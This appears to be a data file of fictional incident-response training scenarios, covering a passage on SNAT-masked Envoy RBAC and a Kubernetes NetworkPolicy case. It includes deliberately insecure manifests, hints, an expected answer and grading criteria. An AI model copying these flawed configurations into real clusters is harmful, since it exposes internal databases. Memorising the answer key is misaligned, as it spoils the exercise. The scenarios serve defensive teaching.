      '`LEDGER-SVC-01` left `tls_require_client_cert: false` and retained a legacy `source_ip_cidr: "10.150.10.0/24"` entry inside `principals_any` alongside its SPIFFE URI rule. Because `EW-PROXY-01` (`10.150.10.2`) accepted traffic from `10.150.80.0/24` and SNAT-rewrote the source IP to `10.150.10.2`, Envoy authorized unauthenticated requests based solely on the proxy’s IP.',
    primaryFinding1:
      'Configures `tls_require_client_cert: false` and `principals_any` permitting `source_ip_cidr: "10.150.10.0/24"` without a SPIFFE certificate.',
    primaryConclusion1:
      'Downgrades cryptographic Zero Trust identity enforcement to a flat subnet IP trust model.',
    primaryFinding2:
      'Logs `EW-PROXY-01` SNAT-translating `10.150.80.77` to `10.150.10.2`, followed by `LEDGER-SVC-01` authorizing `peer_spiffe="NONE"` via `source_ip_cidr:10.150.10.0/24`.',
    primaryConclusion2:
      'Proves proxy SNAT identity loss allowed a low-trust CI runner to impersonate a trusted subnet.',
    extraFinding3:
      'Confirms 100% of legitimate `checkout-svc` traffic already uses SPIFFE mTLS and shows an untrusted PR build job on `10.150.80.77` triggered the call.',
    extraConclusion3:
      'Verifies the legacy IP fallback can be safely removed immediately without disrupting production checkout traffic.',
    containmentSteps: [
      'Block `10.150.80.0/24` (CI runners) from reaching `EW-PROXY-01` (`10.150.10.2`) and `10.150.20.0/24`, and revert the unauthorized `/internal/transfer-hold` on `ACC-992`.',
      'Quarantine `CI-RUNNER-07` (`10.150.80.77`) and restrict untrusted fork PR workflows from running on internal-network runners.',
    ],
    remediationSteps: [
      'Set `tls_require_client_cert: true` and remove `source_ip_cidr: "10.150.10.0/24"` from `ledger-internal-allow` on `LEDGER-SVC-01` so every request must authenticate via `spiffe://corp.internal/ns/prod/sa/checkout-svc`.',
      'Decommission unneeded TCP-passthrough SNAT paths on `EW-PROXY-01` for east-west microservices, enforcing end-to-end mTLS workload identity.',
      'Enforce default-deny microsegmentation isolating CI/CD runner pools (`10.150.80.0/24`) from all production service subnets.',
    ],
    recoverySteps: [
      'Reload Envoy RBAC configuration on `LEDGER-SVC-01` and confirm `CHECKOUT-SVC-01` (`10.150.10.15`) transactions continue with zero errors.',
    ],
    verificationSteps: [
      'Test an unauthenticated TLS request via `10.150.10.2` to `LEDGER-SVC-01:8443` without the `checkout-svc` SPIFFE certificate and verify TLS handshake / HTTP 403 RBAC rejection.',
      'Verify network policy tests from `10.150.80.77` toward `10.150.10.0/24` and `10.150.20.0/24` drop packets.',
    ],
    keyTakeaways: [
      'Zero Trust principles forbid relying on network location (`source_ip_cidr`) for service authorization—especially behind SNAT proxies that collapse all callers onto a trusted internal IP.',
      'Temporary migration fallbacks (`tls_require_client_cert: false`) silently negate SPIFFE/mTLS guarantees until removed.',
    ],
    cybersecurityConcepts: ['Zero Trust Workload Identity (SPIFFE)', 'SNAT Identity Masquerading', 'CI/CD Microsegmentation'],
  },
  {
    code: 'K8S',
    domain: 'Kubernetes and Container Network Security',
    environment: 'Production Kubernetes Cluster (EKS / Calico NetworkPolicy)',
    titles: {
      Easy: 'Permissive Kubernetes NetworkPolicy Namespace Selector Exposing Secrets Vault Pod',
      Medium: 'Auto-Mounted Cluster-Admin ServiceAccount Token and Missing Egress NetworkPolicy in Worker Pod',
      Hard: 'Kubernetes NetworkPolicy OR-Selector Trap and HostNetwork Pod Bypassing Namespace Isolation',
      Expert: 'Multi-Stage Kubernetes Breach: Privileged Pod Escape, Calico Policy Selector Mismatch, and Kubelet API Exposure',
    },
    severityByDifficulty: { Easy: 'High', Medium: 'High', Hard: 'High', Expert: 'Critical' },
    briefing:
      'Fictional training scenario: Runtime security telemetry in production cluster `prod-eks-01` alerted that a pod (`img-resizer-6d8f`, IP 10.244.3.18) in untrusted namespace `media-workers` connected directly to internal PostgreSQL pod `vault-db-0` (IP 10.244.1.25:5432) in namespace `core-sec`, despite a `NetworkPolicy` deployed in `core-sec`.',
    objective:
      'Inspect the Kubernetes `NetworkPolicy` YAML and Calico flow logs to determine why `img-resizer-6d8f` (10.244.3.18) was permitted to reach `vault-db-0` (10.244.1.25:5432), and provide the exact policy and pod hardening fixes.',
    coreArtifacts: [
      {
        label: 'core-sec NetworkPolicy Manifest (allow-auth-api-only.yaml)',
        category: 'Kubernetes YAML Manifest',
        formatHint: 'yaml',
        content: [
          'apiVersion: networking.k8s.io/v1',
          'kind: NetworkPolicy',
          'metadata:',
          '  name: allow-auth-api-only',
          '  namespace: core-sec',
          'spec:',
          '  podSelector:',
          '    matchLabels:',
          '      app: vault-db',
          '  policyTypes:',
          '    - Ingress',
          '  ingress:',
          '    - from:',
          '        - namespaceSelector:',
          '            matchLabels:',
          '              kubernetes.io/metadata.name: core-auth',
          '        - podSelector:',
          '            matchLabels:',
          '              role: db-client',
          '      ports:',
          '        - protocol: TCP',
          '          port: 5432',
        ].join('\n'),
      },
      {
        label: 'Calico CNI Flow Log & Pod Labels Snapshot',
        category: 'Kubernetes CNI Telemetry',
        formatHint: 'syslog',
        content: [
          '2026-12-03T11:24:09Z calico-node[1904]: action=ALLOW proto=TCP src=10.244.3.18:48210 (ns=media-workers pod=img-resizer-6d8f) dst=10.244.1.25:5432 (ns=core-sec pod=vault-db-0) policy=knp.default.allow-auth-api-only',
          '# kubectl get pod img-resizer-6d8f -n media-workers --show-labels:',
          'NAME               READY   STATUS    IP            LABELS',
          'img-resizer-6d8f   1/1     Running   10.244.3.18   app=img-resizer,role=db-client',
          '# kubectl get ns media-workers --show-labels:',
          'NAME            STATUS   LABELS',
          'media-workers   Active   env=prod,kubernetes.io/metadata.name=core-auth-legacy',
          '# kubectl get networkpolicy -n core-sec -> allow-auth-api-only, allow-same-env-metrics',
        ].join('\n'),
      },
    ],
    extraArtifacts: [
      {
        label: 'core-sec Secondary NetworkPolicy (allow-same-env-metrics.yaml)',
        category: 'Kubernetes YAML Manifest',
        formatHint: 'yaml',
        content: [
          'apiVersion: networking.k8s.io/v1',
          'kind: NetworkPolicy',
          'metadata:',
          '  name: allow-same-env-metrics',
          '  namespace: core-sec',
          'spec:',
          '  podSelector: {}',
          '  policyTypes: [Ingress]',
          '  ingress:',
          '    - from:',
          '        - namespaceSelector:',
          '            matchLabels:',
          '              env: prod',
          '      ports:',
          '        - protocol: TCP',
          '          port: 9100',
          '        - protocol: TCP',
          '          port: 5432',
        ].join('\n'),
      },
      {
        label: 'media-workers Pod Spec Excerpt (img-resizer-6d8f)',
        category: 'Kubernetes YAML Manifest',
        formatHint: 'yaml',
        content: [
          'spec:',
          '  automountServiceAccountToken: true',
          '  containers:',
          '    - name: resizer',
          '      image: registry.corp.internal/media/resizer:1.4.2',
          '      securityContext:',
          '        runAsNonRoot: false',
          '        allowPrivilegeEscalation: true',
        ].join('\n'),
      },
      {
        label: 'vault-db-0 PostgreSQL Connection Log (10.244.1.25)',
        category: 'Database Log',
        formatHint: 'syslog',
        content: [
          '2026-12-03T11:24:09Z vault-db-0 postgres[88]: connection received: host=10.244.3.18 port=48210',
          '2026-12-03T11:24:09Z vault-db-0 postgres[88]: FATAL: pg_hba.conf rejects connection for host "10.244.3.18", user "postgres", SSL off',
        ].join('\n'),
      },
      {
        label: 'Kubernetes Audit Log for core-sec Policies',
        category: 'Kubernetes Audit JSON',
        formatHint: 'json',
        content: JSON.stringify(
          {
            stageTimestamp: '2026-12-02T18:10:00Z',
            verb: 'patch',
            user: { username: 'platform-helm-ci' },
            objectRef: { namespace: 'core-sec', resource: 'networkpolicies', name: 'allow-auth-api-only' },
            note: 'YAML list dash placed before podSelector split namespaceSelector and podSelector into two separate OR entries instead of a combined AND peer.',
          },
          null,
          2
        ),
      },
    ],
    topology: {
      summary: 'Pod img-resizer-6d8f (10.244.3.18) in namespace media-workers reaching vault-db-0 (10.244.1.25) in namespace core-sec.',
      nodes: [
        { id: 'mediaPod', label: 'img-resizer-6d8f', type: 'server', ipOrCidr: '10.244.3.18', zone: 'ns: media-workers', evidenceIds: ['ev-2'] },
        { id: 'cni', label: 'Calico CNI Policy Engine', type: 'firewall', ipOrCidr: '10.244.0.1', zone: 'prod-eks-01', evidenceIds: ['ev-1', 'ev-2'] },
        { id: 'authPod', label: 'auth-api-pod', type: 'server', ipOrCidr: '10.244.2.10', zone: 'ns: core-auth', evidenceIds: ['ev-1'] },
        { id: 'vaultDb', label: 'vault-db-0', type: 'server', ipOrCidr: '10.244.1.25', zone: 'ns: core-sec', evidenceIds: ['ev-1', 'ev-2'] },
      ],
      links: [
        { from: 'mediaPod', to: 'cni', label: 'Pod Overlay', protocol: 'TCP/5432' },
        { from: 'authPod', to: 'cni', label: 'Authorized Peer', protocol: 'TCP/5432' },
        { from: 'cni', to: 'vaultDb', label: 'core-sec Ingress', protocol: 'TCP/5432' },
      ],
    },
    hints: [
      'Examine how Kubernetes `NetworkPolicy` evaluates additive policies and YAML list dashes (`-`) under `ingress[*].from`.',
      'Notice two separate issues: `allow-auth-api-only` split `namespaceSelector` and `- podSelector` into two OR peers, AND additive policy `allow-same-env-metrics` opens TCP/5432 to every namespace labeled `env=prod` (including `media-workers`).',
      'Combine `namespaceSelector` and `podSelector` into a single `from` list item (AND logic), remove TCP/5432 from broad `env=prod` metrics policies (adding default-deny ingress/egress), and harden `img-resizer` securityContext/egress.',
    ],
    expectedAnswer:
      'Kubernetes `NetworkPolicy` rules are additive (union/OR across policies) and list items under `ingress[*].from` are also evaluated as logical OR. In `allow-auth-api-only`, a stray YAML list dash (`- podSelector`) split `namespaceSelector` (`core-auth`) and `podSelector` (`role: db-client`) into two separate OR clauses (allowing ANY pod in `core-auth` OR any pod in `core-sec` with `role=db-client`), while `media-workers` carried `env=prod` which matched the additive `allow-same-env-metrics` policy permitting TCP/5432 across all `env=prod` namespaces to `podSelector: {}` in `core-sec`. Fix `allow-auth-api-only` by removing the second `-` so `namespaceSelector` (`kubernetes.io/metadata.name: core-auth`) and `podSelector` (`role: db-client`) belong to the same `from` object (logical AND), remove port `5432` (and scope metrics strictly to Prometheus namespace/pods) in `allow-same-env-metrics`, deploy default-deny Ingress and Egress `NetworkPolicy` manifests in `core-sec` and `media-workers`, and harden `img-resizer` (`automountServiceAccountToken: false`, `runAsNonRoot: true`, `allowPrivilegeEscalation: false`).',
    evaluationCriteria: [
      'Identify the YAML `- podSelector` OR-vs-AND list-item bug in `allow-auth-api-only` AND the additive `env=prod` TCP/5432 exposure enabling `10.244.3.18` (`media-workers`) to reach `10.244.1.25:5432`.',
      'Provide the corrected Kubernetes `NetworkPolicy` semantics combining `namespaceSelector` (`core-auth`) and `podSelector` (`role: db-client`) in a single `from` peer entry (AND logic) while removing TCP/5432 from broad namespace policies.',
      'Include default-deny egress/ingress enforcement and pod runtime hardening (`automountServiceAccountToken: false`, non-root `securityContext`).',
    ],
    incidentSummary:
      'Untrusted worker pod `img-resizer-6d8f` (`10.244.3.18`) in namespace `media-workers` reached `vault-db-0` (`10.244.1.25:5432`) in `core-sec` due to additive Kubernetes `NetworkPolicy` union rules (`env=prod` opening TCP/5432) compounded by an OR-vs-AND YAML list-dash error in `allow-auth-api-only`.',
    rootCause:
      'In Kubernetes `NetworkPolicy`, multiple policies selecting a pod combine additively, and separate array items under `from:` act as logical OR. `allow-auth-api-only` accidentally placed a leading `-` before `podSelector` (splitting intended AND into OR), while `core-sec` also permitted TCP/5432 from any `env=prod` namespace (including `media-workers`), and `media-workers` lacked egress `NetworkPolicy` restrictions.',
    primaryFinding1:
      'Places `- namespaceSelector` and `- podSelector` as two separate YAML array items under `ingress[0].from` in `allow-auth-api-only`.',
    primaryConclusion1:
      'Turns an intended AND restriction (`core-auth` AND `role=db-client`) into two overbroad OR conditions.',
    primaryFinding2:
      'Logs Calico permitting `10.244.3.18` (`ns=media-workers`, labeled `env=prod`) to `10.244.1.25:5432` (`vault-db-0`).',
    primaryConclusion2:
      'Proves cross-namespace TCP/5432 reachability from an untrusted media processing pod into `core-sec`.',
    extraFinding3:
      'Reveals secondary policy `allow-same-env-metrics` (`podSelector: {}` in `core-sec`) permitting TCP `9100` and TCP `5432` from any namespace labeled `env: prod`.',
    extraConclusion3:
      'Demonstrates the additive cross-namespace permit path that exposed `vault-db-0:5432` to `media-workers` alongside the OR-selector flaw.',
    containmentSteps: [
      'Apply an immediate default-deny Egress `NetworkPolicy` in `media-workers` (or delete/isolate pod `img-resizer-6d8f`) and remove port `5432` from `allow-same-env-metrics` in `core-sec`.',
      'Inspect `img-resizer-6d8f` container filesystem and image processes to determine what triggered the `10.244.1.25:5432` probe.',
    ],
    remediationSteps: [
      'Rewrite `allow-auth-api-only` so `namespaceSelector` (`kubernetes.io/metadata.name: core-auth`) and `podSelector` (`role: db-client`) share a single `- namespaceSelector: ... podSelector: ...` list entry (logical AND).',
      'Deploy baseline `default-deny-all` Ingress and Egress `NetworkPolicy` manifests in `core-sec` and `media-workers`, scoping Prometheus scraping strictly to port `9100` from the `monitoring` namespace.',
      'Harden `media-workers` pod specs with `automountServiceAccountToken: false`, `runAsNonRoot: true`, `allowPrivilegeEscalation: false`, and `readOnlyRootFilesystem: true`.',
    ],
    recoverySteps: [
      'Redeploy hardened `img-resizer` pods from a verified clean image digest and confirm legitimate `core-auth` pods retain PostgreSQL TLS connectivity to `vault-db-0:5432`.',
    ],
    verificationSteps: [
      'Test TCP/5432 connectivity from `media-workers` (and from a non-`db-client` pod inside `core-auth`) to `10.244.1.25:5432` and verify CNI drops both connections.',
      'Audit all `NetworkPolicy` YAML manifests in CI with `kube-linter` / OPA Gatekeeper rules flagging split `- podSelector` OR peers and overbroad `env=prod` database ports.',
    ],
    keyTakeaways: [
      'A single extra hyphen (`-`) under Kubernetes `NetworkPolicy` `ingress.from` silently flips a strict AND condition (`namespaceSelector` + `podSelector`) into a dangerous OR condition.',
      'Because Kubernetes NetworkPolicies are purely additive, a single broad namespace policy opening port 5432 overrides every narrower policy in the same namespace.',
    ],
    cybersecurityConcepts: ['Kubernetes NetworkPolicy AND/OR Semantics', 'Additive CNI Policy Isolation', 'Pod Runtime Hardening'],
  },
];
